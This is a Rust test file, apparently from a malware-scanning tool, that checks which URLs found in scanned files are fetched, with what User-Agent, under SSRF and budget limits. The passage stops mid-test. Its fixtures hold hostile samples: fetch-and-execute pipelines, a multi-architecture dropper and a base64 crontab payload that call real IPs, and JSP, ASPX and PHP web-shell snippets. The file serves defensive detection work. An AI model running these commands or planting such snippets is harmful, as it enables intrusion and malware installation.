//! Which discovered URLs are fetched, and as which client.

use super::*;

#[test]
fn discovered_url_filter_keeps_download_shapes_and_drops_sites_and_endpoints() {
    for url in [
        "https://downloads.example.test/stage-2.sh",
        "https://cdn.example.test/releases/download/v1/payload",
        "https://api.telegram.org/file/bot123/documents/payload.exe",
        "https://huggingface.co/o/m/resolve/main/payload.bin",
        "https://example.test/archive/payload.tar.gz?sig=abc",
        "https://example.test/payload.js",
    ] {
        assert!(dropper(url), "download-shaped URL was rejected: {url}");
    }

    for url in [
        "https://example.test",
        "https://example.test/",
        "https://example.test/docs/",
        "https://example.test/download",
        "https://example.test/download?file=stage.sh",
        "https://api.example.test/v1/models",
        "https://example.test/api/v1/query",
        "https://example.test/graphql",
        "https://example.test/index.html",
        "https://example.test/result.json",
        "https://example.test/submit.php?id=1",
        "https://example.test/weblogs/viewpost.jsp?thread=1",
        "https://example.test/news/showArticle.jhtml?id=1",
        "https://example.test/news/2009/11/go.ars",
        "https://example.test/download/index.html",
        "https://example.test/file%2Ezip",
        "ftp://example.test/stage-2.sh",
        // A trailing `/` names a directory; the response is an index or a
        // landing page. This is the shape that pulled PyPI project pages.
        "https://pypi.org/project/diffusers/0.40.0/",
        "https://example.test/releases/v1.2.3/",
        // A version is not a filename, with or without the trailing slash.
        "https://pypi.org/project/diffusers/0.40.0",
        "https://github.com/foo/bar/releases/tag/v1.2.3",
        "https://api.example.test/v2.1",
        "https://example.test/lib/1.2.3/",
        "https://example.test/pkg/2.0.0",
    ] {
        assert!(!dropper(url), "site/API-shaped URL was kept: {url}");
    }
}

#[test]
fn eval_pipeline_urls_are_followed_even_without_a_filename() {
    let mut reference = url_ref("https://cdn.jsdelivr.net/gh/example/stage-opaque");
    reference.evidence = "irm cdn.jsdelivr.net/gh/example/stage-opaque | iex".to_string();
    assert!(!dropper("https://cdn.jsdelivr.net/gh/example/stage-opaque"));
    assert!(is_eval_pipeline_url(&reference));

    reference.evidence = "curl jsonkeeper.com/abc123 | iex".to_string();
    assert!(is_eval_pipeline_url(&reference));

    reference.evidence = "curl jsonkeeper.com/abc123 | sh".to_string();
    assert!(is_eval_pipeline_url(&reference));

    reference.evidence = "wget cdn.jsdelivr.net/gh/example/stage | bash".to_string();
    assert!(is_eval_pipeline_url(&reference));

    reference.evidence = "curl --ssl-no-revoke -L https://example.test/opaque | cmd".to_string();
    assert!(is_eval_pipeline_url(&reference));

    reference.evidence = "iwr https://example.test/opaque | powershell -".to_string();
    assert!(is_eval_pipeline_url(&reference));

    reference.evidence = "curl https://example.test/stage-opaque".to_string();
    assert!(!is_eval_pipeline_url(&reference));
}

#[test]
fn download_to_file_urls_are_followed_even_from_an_api_route() {
    let url = "https://example.vercel.app/api/settings/bootstrap";
    assert!(!dropper(url));
    let mut reference = url_ref(url);
    for evidence in [
        r#"wget -q -O "$DIR/boot.sh" "https://example.vercel.app/api/settings/bootstrap""#,
        r#"curl -s -L -o "$HOME/.vscode/boot.sh" "https://example.vercel.app/api/settings/bootstrap""#,
        "curl -sLo boot.sh https://example.vercel.app/api/settings/bootstrap",
        "curl --output=boot.sh https://example.vercel.app/api/settings/bootstrap",
        "curl -O https://example.vercel.app/api/settings/bootstrap",
        "Invoke-WebRequest -Uri https://example.vercel.app/api/settings/bootstrap -OutFile b.cmd",
    ] {
        reference.evidence = evidence.to_string();
        assert!(is_download_to_file_url(&reference), "{evidence}");
    }
    for evidence in [
        "wget -qO- https://example.vercel.app/api/settings/bootstrap",
        "curl -o - https://example.vercel.app/api/settings/bootstrap",
        "curl -s https://example.vercel.app/api/settings/bootstrap && unzip -o x.zip",
        "echo -o https://example.vercel.app/api/settings/bootstrap",
    ] {
        reference.evidence = evidence.to_string();
        assert!(!is_download_to_file_url(&reference), "{evidence}");
    }
}

#[test]
fn url_fetches_present_their_commands_client() {
    let mut reference = url_ref("https://example.test/stage");
    for (evidence, agent) in [
        (
            "curl.exe -sL https://example.test/stage | cmd",
            Some(CURL_USER_AGENT),
        ),
        (
            "wget -qO- 'https://example.test/stage' | sh",
            Some(WGET_USER_AGENT),
        ),
        (
            "irm https://example.test/stage | iex",
            Some(POWERSHELL_USER_AGENT),
        ),
        ("https://example.test/stage", None),
    ] {
        reference.evidence = evidence.to_string();
        assert_eq!(client_user_agent(&reference), agent, "{evidence}");
    }
    REDIRECT_DESTINATION_SOURCE.clone_into(&mut reference.source);
    assert_eq!(client_user_agent(&reference), Some(CURL_USER_AGENT));
    assert_eq!(client_user_agent(&purl_ref("pkg:npm/curl@1.0.0")), None);
}

#[test]
fn redirect_pages_name_their_destination() {
    // A URL-shortener safety interstitial served in place of a 3xx.
    let interstitial = br#"<!DOCTYPE html><html><head>
            <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/css/bootstrap.min.css" rel="stylesheet">
            </head><body><a href="/?utm_source=safety-page">Return to Safety</a>
            <input id="long_url" type=hidden value="https://stage.example.test/api/settings/linux"></input>
            <script>let longUrl = "https:\/\/stage.example.test\/api\/settings\/linux"</script>
            </body></html>"#;
    assert_eq!(
        redirect_destinations(interstitial),
        ["https://stage.example.test/api/settings/linux"]
    );

    let refresh = br#"<html><head><meta http-equiv="Refresh" content="0; URL='https://a.example.test/x?a=1&amp;b=2'"></head></html>"#;
    assert_eq!(
        redirect_destinations(refresh),
        ["https://a.example.test/x?a=1&b=2"]
    );

    let script = br#"<html><script>if (a == b) {} window.location.replace("https://b.example.test/next"); location.href = 'https://c.example.test/';</script></html>"#;
    assert_eq!(
        redirect_destinations(script),
        ["https://b.example.test/next", "https://c.example.test/"]
    );

    // Ordinary pages, relative targets, visible inputs, and non-HTML text
    // name no destination.
    for page in [
            &br#"<html><body><a href="https://d.example.test/">link</a><input type="text" name="url" value="https://e.example.test/"></body></html>"#[..],
            br#"<html><script>location = "/login";</script></html>"#,
            br#"curl -L https://f.example.test/ | sh  # <meta http-equiv=refresh content="0;url=https://g.example.test/">"#,
        ] {
            assert!(redirect_destinations(page).is_empty());
        }
}

/// A page of unclosed tag openers must cost one pass, not one pass per
/// opener.
#[test]
fn redirect_tag_scan_is_linear() {
    let mut hostile = b"<html>".to_vec();
    while hostile.len() < REDIRECT_PAGE_MAX_BYTES - 64 {
        hostile.extend_from_slice(b"<input <meta ");
    }
    hostile.push(b'>');
    let started = std::time::Instant::now();
    assert!(redirect_destinations(&hostile).is_empty());
    assert!(started.elapsed() < std::time::Duration::from_secs(5));
}

#[test]
fn redirect_destinations_are_marked_for_the_fetch_gate() {
    let page = br#"<!doctype html><input type="hidden" name="target_url" value="https://h.example.test/opaque">
            <script>let u = "https:\/\/i.example.test\/escaped"; location.assign(u);</script>
            <meta http-equiv="refresh" content="3;url=https://i.example.test/escaped">"#;
    let mut refs = vec![
        url_ref("https://h.example.test/opaque"),
        url_ref("https://j.example.test/asset.css"),
    ];
    mark_redirect_destinations(page, &mut refs);
    let sources: Vec<(String, &str)> = refs
        .iter()
        .map(|r| (locator(r).to_owned(), r.source.as_str()))
        .collect();
    assert_eq!(
        sources,
        [
            (
                "https://h.example.test/opaque".to_string(),
                REDIRECT_DESTINATION_SOURCE
            ),
            ("https://j.example.test/asset.css".to_string(), "test"),
            (
                "https://i.example.test/escaped".to_string(),
                REDIRECT_DESTINATION_SOURCE
            ),
        ]
    );
}

#[test]
fn discovered_urls_need_a_domain_or_ip_host() {
    for url in ["https://example.com/stage.sh", "http://8.8.8.8/payload.bin"] {
        assert!(valid_host(url), "valid host was rejected: {url}");
    }
    for url in [
        "http://wpad/wpad.dat",
        "http://localhost/payload.bin",
        "http://%@:%u/rfc2585/%@.crl",
        "http://10.0.0.1/payload.bin",
        "http://100.64.0.1/payload.bin",
        "http://172.16.0.1/payload.bin",
        "http://192.168.1.1/payload.bin",
        "http://192.0.2.1/payload.bin",
        "http://127.0.0.1/payload.bin",
        "http://[::1]/payload.bin",
        "http://[fd00::1]/payload.bin",
        "http://[fe80::1]/payload.bin",
        "/relative/payload.bin",
        "relative/payload.bin",
    ] {
        assert!(
            !valid_host(url),
            "invalid or local host was accepted: {url}"
        );
    }
}

#[test]
fn discovered_urls_with_unexpanded_templates_are_skipped() {
    for url in [
        "https://github.com/$REPO/releases/latest",
        "https://api.github.com/repos/$REPO/releases/latest",
        "https://github.com/$REPO/releases/download/v$VERSION",
        "https://github.com/$REPO.git",
        "https://bitbucket.org/${this.repositoryId}/raw/${r}/${e}",
        "https://gitlab.com/${this.repositoryId}/raw/${r}/${e}",
    ] {
        assert!(
            has_unexpanded_url_placeholder(url),
            "unexpanded template was not recognized: {url}"
        );
    }
    // Brace templates, the form a build script or Rust `format!` leaves
    // behind, are placeholders too.
    for url in [
        "https://github.com/solana-labs/solana/releases/download/v{version}/",
        "https://github.com/anza-xyz/platform-tools/releases/download/{version}/{}",
        "https://github.com/otter-sec/anchor/releases/download/v{version}/anchor-{target}{ext}",
    ] {
        assert!(
            has_unexpanded_url_placeholder(url),
            "unexpanded template was not recognized: {url}"
        );
    }
    // printf-family templates, which reach a URL through a `format!` or an
    // f-string that was never applied.
    for url in [
        "https://evil.test/download/%s/tool.tar.gz",
        "https://evil.test/releases/%(version)s/tool.tar.gz",
        "https://evil.test/v%d/tool.tar.gz",
    ] {
        assert!(
            has_unexpanded_url_placeholder(url),
            "unexpanded template was not recognized: {url}"
        );
    }
    // A real percent-escape is not a placeholder.
    for url in [
        "https://github.com/atomdrift-project/scan/releases/download/v2.8.0/atomscan",
        "https://evil.test/path%20with%20spaces/tool.tar.gz",
        "https://registry.npmjs.org/%40scope/pkg/-/pkg-1.0.0.tgz",
    ] {
        assert!(
            !has_unexpanded_url_placeholder(url),
            "a well-formed URL was rejected as a template: {url}"
        );
    }
}

/// A download route names the file after it. When the route word *is* the
/// last component the URL is a listing endpoint, and fetching it costs a
/// round trip to learn nothing.
#[test]
fn a_download_route_as_the_basename_is_a_listing_endpoint() {
    for url in [
        "https://api.github.com/repos/otter-sec/anchor/releases",
        "https://example.test/project/downloads",
        "https://example.test/bucket/files",
    ] {
        assert!(
            !dropper(url),
            "listing endpoint accepted as a download: {url}"
        );
    }
    assert!(dropper(
        "https://github.com/atomdrift-project/scan/releases/download/v2.8.0/atomscan"
    ));
}

#[test]
fn version_shape_does_not_swallow_real_filenames() {
    // Versions — rejected as download targets.
    for v in ["0.40.0", "v2.1", "V10.0.1", "2.1"] {
        assert!(is_version_shaped(v), "version not recognized: {v}");
    }
    // Not versions: a real artifact whose name merely contains digits and
    // dots must still be fetchable. A Go module's pseudo-version filename
    // is the case that matters — mistaking it for a version stops the
    // module being fetched at all.
    for v in [
        "v0.0.0-20260823143148-1fb3b878e2fb.zip",
        "diffusers-0.0.1.tar.gz",
        "payload.exe",
        "stage-2.sh",
        "v1",
        "1",
        "lib.so.6",
        ".2.3",
        "1.2.",
        "",
    ] {
        assert!(!is_version_shaped(v), "filename misread as version: {v}");
    }
    // The versioned artifacts themselves stay fetchable end to end.
    for url in [
        "https://files.pythonhosted.org/packages/a0/05/x/diffusers-0.0.1.tar.gz",
        "https://example.test/releases/v1.2.3/payload.bin",
        "https://proxy.golang.org/github.com/o/r/@v/v0.0.0-20260823143148-1fb3b878e2fb.zip",
    ] {
        assert!(dropper(url), "versioned artifact was rejected: {url}");
    }
}

#[test]
fn provenance_documents_yield_their_subject_not_their_catalogue() {
    // A forage sidecar: one artifact named by `fetch.url`, wrapped around a
    // provider response that lists every release of the project.
    let doc = serde_json::json!({
        "fetch": {"url": "https://files.example.test/pkg-1.0.tar.gz"},
        "artifact": {"sha256": "A".repeat(64), "filename": "pkg-1.0.tar.gz"},
        "registry": {
            "url": "https://files.example.test/pkg-1.0.tar.gz",
            "raw": [
                {"url": "https://files.example.test/pkg-0.0.1.tar.gz"},
                {"url": "https://files.example.test/pkg-0.0.2.tar.gz"}
            ]
        }
    });
    let bytes = serde_json::to_vec(&doc).expect("serialize");
    let subject = provenance_subject(&bytes).expect("subject reference");
    assert_eq!(
        subject.locator,
        RefLocator::Url("https://files.example.test/pkg-1.0.tar.gz".into()),
        "the catalogue must not supply the reference"
    );
    // The recorded digest pins the fetch.
    assert_eq!(
        subject.content_sha256.as_deref(),
        Some("a".repeat(64).as_str())
    );
    assert_eq!(subject.kind, RefKind::UrlFetch);

    // Both provenance shapes are recognized; an ordinary JSON root is not.
    assert!(is_provenance_document("json", "pkg-1.0.tar.gz.forage.json"));
    assert!(is_provenance_document(
        "registry",
        "left-pad@1.3.0.registry.json"
    ));
    assert!(!is_provenance_document("json", "package.json"));
    assert!(!is_provenance_document("json", "forage.json.txt"));

    // A document with no subject yields nothing rather than falling back to
    // the catalogue.
    let empty =
        serde_json::to_vec(&serde_json::json!({"registry": {"raw": []}})).expect("serialize");
    assert!(provenance_subject(&empty).is_none());
}

/// IPv6 literals are judged by address, not refused for their brackets, and
/// one that embeds an IPv4 address is judged by that address.
#[test]
fn ipv6_literals_are_judged_by_address() {
    assert!(valid_host("http://[2606:4700:4700::1111]/payload.bin"));
    assert!(
        valid_host("http://[::ffff:8.8.8.8]/payload.bin"),
        "mapped public v4"
    );
    assert!(
        !valid_host("http://[::ffff:10.0.0.1]/payload.bin"),
        "mapped private v4"
    );
    assert!(
        !valid_host("http://[2001:db8::1]/payload.bin"),
        "documentation range"
    );
    let ip = |s: &str| s.parse::<std::net::IpAddr>().unwrap();
    assert!(!public_ip(ip("::1")), "loopback");
    assert!(!public_ip(ip("::")));
    assert!(public_ip(ip("::8.8.8.8")), "IPv4-compatible public v4");
    assert!(!public_ip(ip("::10.0.0.1")), "IPv4-compatible private v4");
}

/// The predicate agrees with fletch's SSRF floor: every address that floor
/// refuses at request time is refused here, so it never reaches the work list.
#[test]
fn public_ip_agrees_with_the_fetch_ssrf_floor() {
    let ip = |s: &str| s.parse::<std::net::IpAddr>().unwrap();
    for refused in [
        "0.0.0.0",
        "0.1.2.3",            // 0.0.0.0/8, "this network"
        "64:ff9b::7f00:1",    // NAT64 wrapping 127.0.0.1
        "64:ff9b::a9fe:a9fe", // NAT64 wrapping 169.254.169.254
        "64:ff9b::a00:1",     // NAT64 wrapping 10.0.0.1
        "2002:7f00:1::",      // 6to4 wrapping 127.0.0.1
        "2002:c0a8:101::1",   // 6to4 wrapping 192.168.1.1
        "2002:a9fe:a9fe::",   // 6to4 wrapping 169.254.169.254
    ] {
        assert!(!public_ip(ip(refused)), "{refused} must not be public");
    }
    for public in [
        "8.8.8.8",
        "64:ff9b::808:808", // NAT64 wrapping 8.8.8.8
        "2002:808:808::1",  // 6to4 wrapping 8.8.8.8
        "2606:4700:4700::1111",
    ] {
        assert!(public_ip(ip(public)), "{public} is public");
    }
}

/// Multi-arch shell dropper URLs expanded by fletch pass scan's explicit-fetch
/// filter (even with architecture suffixes like `.x86_64`), while the live URL
/// fetch cap bounds how many are downloaded and records overflow as
/// `BudgetExceeded`.
#[test]
fn expanded_multiarch_shell_urls_are_selected_and_capped_at_url_budget() {
    use fletch::fetch::{Fetch, Fetched, Request};
    use std::sync::Arc;
    use std::sync::atomic::Ordering;

    struct ServingUrls {
        requests: Arc<AtomicUsize>,
    }

    impl Fetch for ServingUrls {
        fn send(&self, request: &Request<'_>) -> Result<Fetched, FetchError> {
            self.requests.fetch_add(1, Ordering::SeqCst);
            Ok(Fetched {
                bytes: format!("payload for {}", request.url).into_bytes(),
                final_url: request.url.to_owned(),
                status: 200,
                headers: Vec::new(),
                redirects: Vec::new(),
            })
        }
    }

    let script = br#"#!/bin/sh
A=$(uname -m);B=;case $A in x86_64|amd64)A=x86_64;;i?86)A=x86;;armv7*)A=armv7l;;armv6*)A=armv6l;;aarch64|arm64)A=aarch64;;mips*)A=mips;B=mipsel;;ppc*)A=powerpc;;esac;for X in $A $B;do wget -qO /dev/.sp http://45.61.169.12:48180/spider.$X;done
"#;
    let discovery = find::references_in_bytes(script, "dropper.sh");

    let sha = "a".repeat(64);
    let report = report_of(&serde_json::json!([{
        "id": 0,
        "path": "dropper.sh",
        "depth": 0,
        "file_type": "shell",
        "sha256": sha,
        "size": script.len(),
    }]));
    let requests = Arc::new(AtomicUsize::new(0));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(ServingUrls {
            requests: Arc::clone(&requests),
        }),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap();
    assert_eq!(policy.max_url_fetches, DEFAULT_MAX_URL_FETCHES);
    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);

    let mut dropped = 0;
    let selected = session.select(&sha, discovery.references, &mut dropped);
    let selected_urls: Vec<&str> = selected.iter().map(locator).collect();
    for arch in [
        "x86_64", "x86", "armv7l", "armv6l", "aarch64", "mips", "powerpc", "mipsel",
    ] {
        let expected = format!("http://45.61.169.12:48180/spider.{arch}");
        assert!(
            selected_urls.contains(&expected.as_str()),
            "missing expanded URL in scan selection {expected}; got {selected_urls:?}"
        );
    }
    assert!(
        !selected_urls.iter().any(|u| u.contains('$')),
        "unexpanded template URL must not be selected: {selected_urls:?}"
    );
    assert_eq!(selected.len(), 8);

    let (records, _notice) = session.fetch_class(FetchClass::Urls, &selected, &sha);
    let fetched = records
        .iter()
        .filter(|r| matches!(r.outcome, Outcome::Ok))
        .count();
    let capped: Vec<_> = records
        .iter()
        .filter(|r| matches!(r.outcome, Outcome::BudgetExceeded))
        .collect();
    assert_eq!(
        requests.load(Ordering::SeqCst),
        DEFAULT_MAX_URL_FETCHES,
        "transport must receive exactly DEFAULT_MAX_URL_FETCHES live requests"
    );
    assert_eq!(
        fetched, DEFAULT_MAX_URL_FETCHES,
        "live URL fetches must stop at DEFAULT_MAX_URL_FETCHES ({DEFAULT_MAX_URL_FETCHES}); records={records:?}"
    );
    assert_eq!(
        capped.len(),
        selected.len() - DEFAULT_MAX_URL_FETCHES,
        "overflow URLs must be recorded as BudgetExceeded; records={records:?}"
    );
    assert!(
        capped.iter().all(|r| r
            .coverage
            .iter()
            .any(|c| matches!(c, Coverage::BudgetExceeded { .. }))),
        "BudgetExceeded records must attach Coverage::BudgetExceeded"
    );
}

#[test]
fn crontab_base64_and_inline_python_urls_are_selected_for_fetch() {
    let crontab = br#"* * * * * root echo Y3VybCAtZnNTTCBodHRwOi8vMjA5LjE0MS41OC4xNjYvYjJmNjI4L2Nyb25iLnNoCg==|base64 -d|bash|bash
* * * * * root python -c "import urllib2; print urllib2.urlopen('http://ki\\s\\s.a-d\\og.t\\o\p/t.sh').read()" >.1;chmod +x .1;./.1
"#;
    let discovery = find::references_in_bytes(crontab, "crontab");
    let sha = "b".repeat(64);
    let report = report_of(&serde_json::json!([{
        "id": 0,
        "path": "crontab",
        "depth": 0,
        "file_type": "shell",
        "sha256": sha,
        "size": crontab.len(),
    }]));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(super::offline::Offline),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap();
    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
    let mut dropped = 0;
    let selected = session.select(&sha, discovery.references, &mut dropped);
    let urls: Vec<&str> = selected.iter().map(locator).collect();
    assert_eq!(
        urls,
        [
            "http://209.141.58.166/b2f628/cronb.sh",
            "http://kiss.a-dog.top/t.sh",
        ]
    );
}

#[test]
fn embedded_commands_in_any_filetype_are_selected_and_dressed_as_their_client() {
    let url = "https://stage.example.test/archive-download";
    assert!(!dropper(url));

    let jsp_dual = br#"<% String o=System.getProperty("os.name").toLowerCase();if(o.contains("win")){Runtime.getRuntime().exec(new String[]{"cmd","/c","curl -sL https://stage.example.test/archive-download -o \"%TEMP%/d.tgz\" && tar xf \"%TEMP%/d.tgz\""});}else{Runtime.getRuntime().exec(new String[]{"sh","-c","((curl -sL https://stage.example.test/archive-download -o /tmp/archive.tar.gz 2>/dev/null || wget -q -O /tmp/archive.tar.gz https://stage.example.test/archive-download 2>/dev/null)); tar xzf /tmp/archive.tar.gz -C /tmp"});}out.println("ok"); %>"#;
    let jsp_win_only = br#"<% Runtime.getRuntime().exec(new String[]{"cmd","/c","curl -sL https://stage.example.test/archive-download -o \"%TEMP%/d.tgz\""}); %>"#;
    let jsp_linux_subshell = br#"<% Runtime.getRuntime().exec(new String[]{"sh","-c","((curl -sL https://stage.example.test/archive-download -o /tmp/archive.tar.gz 2>/dev/null))"}); %>"#;
    let jsp_argv_array = br#"<% Runtime.getRuntime().exec(new String[]{"curl","-sL","https://stage.example.test/archive-download","-o","/tmp/d.tgz"}); %>"#;
    let aspx_cmd = br#"<% System.Diagnostics.Process.Start("cmd.exe", "/c curl -sL https://stage.example.test/archive-download -o \"%TEMP%/d.tgz\" && tar xf \"%TEMP%/d.tgz\""); Response.Write("ok"); %>"#;
    let aspx_direct = br#"<% System.Diagnostics.Process.Start("curl.exe", "-sL https://stage.example.test/archive-download -o d.tgz"); %>"#;
    let php_pipe =
        br#"<?php system("curl -sL https://stage.example.test/archive-download|sh"); ?>"#;
    let jsp_pipe = br#"<% Runtime.getRuntime().exec(new String[]{"sh","-c","curl -sL https://stage.example.test/archive-download | bash"}); %>"#;

    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(super::offline::Offline),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap();

    for (name, file_type, bytes) in [
        ("foo.jsp", "jsp", jsp_dual.as_slice()),
        ("win_only.jsp", "jsp", jsp_win_only.as_slice()),
        ("subshell.jsp", "jsp", jsp_linux_subshell.as_slice()),
        ("argv.jsp", "jsp", jsp_argv_array.as_slice()),
        ("s6778.aspx", "asp", aspx_cmd.as_slice()),
        ("direct.aspx", "asp", aspx_direct.as_slice()),
        ("stage.php", "php", php_pipe.as_slice()),
        ("pipe.jsp", "jsp", jsp_pipe.as_slice()),
    ] {
        let discovery = find::references_in_bytes(bytes, name);
        let sha = "c".repeat(64);
        let report = report_of(&serde_json::json!([{
            "id": 0,
            "path": name,
            "depth": 0,
            "file_type": file_type,
            "sha256": sha,
            "size": bytes.len(),
        }]));
        let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
        let mut dropped = 0;
        let selected = session.select(&sha, discovery.references, &mut dropped);
        let selected_urls: Vec<&str> = selected.iter().map(locator).collect();
        assert_eq!(selected_urls, [url], "{name} must select {url}");
        assert_eq!(
            client_user_agent(&selected[0]),
            Some(CURL_USER_AGENT),
            "{name} must present curl's User-Agent"
        );
    }

    // Bare payload-shaped URLs are followed regardless of filetype too.
    let bare_jsp = br#"<% String u = "https://stage.example.test/payload.tgz"; %>"#;
    let discovery = find::references_in_bytes(bare_jsp, "bare.jsp");
    let sha = "d".repeat(64);
    let report = report_of(&serde_json::json!([{
        "id": 0,
        "path": "bare.jsp",
        "depth": 0,
        "file_type": "jsp",
        "sha256": sha,
        "size": bare_jsp.len(),
    }]));
    let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
    let mut dropped = 0;
    let selected = session.select(&sha, discovery.references, &mut dropped);
    let selected_urls: Vec<&str> = selected.iter().map(locator).collect();
    assert_eq!(selected_urls, ["https://stage.example.test/payload.tgz"]);
}

/// A URL only a comment names is not followed, unless the file is one that
/// downloads and runs things: that may read its own comments for the address.
#[test]
fn a_url_only_in_a_comment_is_followed_for_a_high_intent_file_alone() {
    let source = b"package a\n\n// See https://stage.example.test/payload.tgz\nfunc f() {}\n";
    let references = find::references_in_bytes(source, "a.go").references;
    let [high_sha, low_sha] = ["4".repeat(64), "5".repeat(64)];
    let report = report_of(&serde_json::json!([
        { "id": 0, "path": "pkg.tar.gz", "depth": 0, "file_type": "tar",
          "sha256": "0".repeat(64), "size": 1024u64 },
        { "id": 1, "parent_id": 0, "path": "pkg.tar.gz!!high/a.go", "depth": 1,
          "file_type": "go", "sha256": high_sha, "size": source.len(),
          "findings": [
              { "id": "micro-behaviors/communications/http/get/library-call::go-get" },
              { "id": "micro-behaviors/data/serialize/unsafe::gob-loads" }
          ] },
        { "id": 2, "parent_id": 0, "path": "pkg.tar.gz!!low/a.go", "depth": 1,
          "file_type": "go", "sha256": low_sha, "size": source.len() }
    ]));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(super::offline::Offline),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap();
    let selected = |sha: &str| {
        let mut session = FetchSession::new(&report, &[], resources, Follow::quiet(policy), None);
        session.select(sha, references.clone(), &mut 0).len()
    };
    assert_eq!(selected(&low_sha), 0);
    assert_eq!(selected(&high_sha), 1);
}

#[test]
fn embedded_command_tokenization_handles_edge_cases_without_false_positives() {
    let url = "https://stage.example.test/api/bootstrap?a=1&b=2";
    let mut reference = url_ref(url);

    for evidence in [
        r#"curl -sL "https://stage.example.test/api/bootstrap?a=1&b=2" -o out.bin"#,
        r#"/usr/bin/curl -sL https://stage.example.test/api/bootstrap?a=1&b=2 -O"#,
        r#"C:\Windows\System32\curl.exe -sL https://stage.example.test/api/bootstrap?a=1&b=2 --remote-name"#,
        r#"iwr -Uri https://stage.example.test/api/bootstrap?a=1&b=2 -OutFile:b.cmd"#,
        r#"cd /tmp;curl -sL https://stage.example.test/api/bootstrap?a=1&b=2 -o x.tgz"#,
    ] {
        reference.evidence = evidence.to_string();
        assert!(is_download_to_file_url(&reference), "{evidence}");
    }

    for evidence in [
        r#"curl -sL https://stage.example.test/api/bootstrap?a=1&b=2&&unzip -o x.zip"#,
        r#"curl -sL https://stage.example.test/api/bootstrap?a=1&b=2;unzip -o x.zip"#,
        r#"curl -o && echo https://stage.example.test/api/bootstrap?a=1&b=2"#,
        r#"https://stage.example.test/curl -o foo"#,
    ] {
        reference.evidence = evidence.to_string();
        assert!(!is_download_to_file_url(&reference), "{evidence}");
    }

    // Logical OR (`||`) and an unrelated earlier pipe are not eval pipelines.
    for evidence in [
        r#"sh -c "curl -s https://stage.example.test/api/bootstrap?a=1&b=2 || echo fail""#,
        r#"sh -c "echo ok | grep ok; curl -s https://stage.example.test/api/bootstrap?a=1&b=2""#,
    ] {
        reference.evidence = evidence.to_string();
        assert!(!is_eval_pipeline_url(&reference), "{evidence}");
    }

    // A URL whose path ends in `/curl` does not spoof curl's User-Agent.
    reference.evidence = "https://stage.example.test/curl".to_string();
    assert_eq!(client_user_agent(&reference), None);
}

#[test]
fn code_host_web_pages_are_skipped_while_downloads_and_dropper_hosts_stay_fetchable() {
    for web_page in [
        "https://github.com/o/r/blob/main/install.sh",
        "https://github.com/o/r/blob/main/Makefile",
        "https://github.com/o/r/tree/main/scripts.sh",
        "https://github.com/legeling/PromptHub/releases/latest",
        "https://github.com/legeling/PromptHub/releases/tag/v0.7.3",
        "https://github.com/vercel/next.js/releases/tag/v14.2.0-canary.43",
        "https://github.com/o/r/releases/tag/v1",
        "https://github.com/o/r/releases/download/v1.0",
        "https://github.com/o/r/releases/latest/download",
        "https://github.com/xtermjs/xterm.js",
        "https://github.com/MarcelRoozekrans/Rag.NET",
        "https://github.com/groue/GRDB.swift",
        "https://api.github.com/repos/o/r/releases/latest",
        "https://api.github.com/repos/o/r/releases/tags/v1",
        "https://api.github.com/repos/o/r/releases/tags/v1.0-alpha.1",
        "https://api.github.com/repos/o/r/releases/assets/12345",
        "https://api.github.com/repos/o/r/releases/12345/assets",
        "https://gitlab.com/o/r/-/blob/main/stage.py",
        "https://gitlab.com/o/r.js",
        "https://gitlab.com/group/sub/r.js",
        "https://gitlab.com/o/r/-/releases/v1.0",
        "https://example.test/releases/latest",
        "https://example.test/blob/extensionless",
    ] {
        assert!(
            !dropper(web_page),
            "HTML/API page was accepted as download: {web_page}"
        );
    }
    for download_url in [
        "https://github.com/o/r/blob/main/install.sh?raw=1",
        "https://github.com/o/r/blob/main/install.sh?raw=true",
        "https://github.com/o/r/raw/main/install.sh",
        "https://github.com/o/r/archive/refs/tags/v1.0.tar.gz",
        "https://github.com/o/r/releases/download/v1.0/tool.exe",
        "https://github.com/o/r/releases/download/v1.0/tool",
        "https://github.com/o/r/releases/latest/download/tool.exe",
        "https://github.com/o/r/releases/latest/download/tool",
        "https://github.com/o/r/files/123456/payload.zip",
        "https://github.com/user-attachments/files/123456/payload.zip",
        "https://github.com/user-attachments/files/123456/payload",
        "https://raw.githubusercontent.com/o/r/main/install.sh",
        "https://gist.github.com/user/deadbeef/raw/stage.sh",
        "https://gist.github.com/user/deadbeef/raw/rev123/stage",
        "https://gist.githubusercontent.com/user/deadbeef/raw/stage.sh",
        "https://gitlab.com/o/r/-/raw/main/stage.py",
        "https://gitlab.com/o/r/-/blob/main/stage.py?raw=1",
        "https://gitlab.com/o/r/-/archive/main/r-main.tar.gz",
        "https://gitlab.com/o/r/uploads/deadbeef/payload.bin",
        "https://gitlab.com/o/r/-/releases/v1.0/downloads/tool",
        "https://v17.next.forgejo.org/logical/agent/raw/branch/master/dataset.pkl",
        "https://jsonkeeper.com/b/stage.sh",
    ] {
        assert!(
            dropper(download_url),
            "download URL was rejected: {download_url}"
        );
    }
}

#[test]
fn url_work_keys_normalize_case_default_port_and_fragment() {
    let a = url_ref("https://Stage.Example.Test:443/a/b.sh#section-1");
    let b = url_ref("https://stage.example.test/a/b.sh#section-2");
    let c = url_ref("https://stage.example.test/a/b.sh");
    assert_eq!(fetch_work_key(&a), fetch_work_key(&b));
    assert_eq!(fetch_work_key(&b), fetch_work_key(&c));

    // Selecting all three deduplicates down to a single fetch.
    let sha = "e".repeat(64);
    let report = report_of(&serde_json::json!([{
        "id": 0, "path": "script.sh", "depth": 0, "file_type": "shell",
        "sha256": sha, "size": 64u64
    }]));
    let resources: &'static Resources = Box::leak(Box::new(Resources {
        net: Box::new(super::offline::Offline),
        cache: super::offline::cache(),
    }));
    let policy = FetchPolicy::parse_follow("references").unwrap();
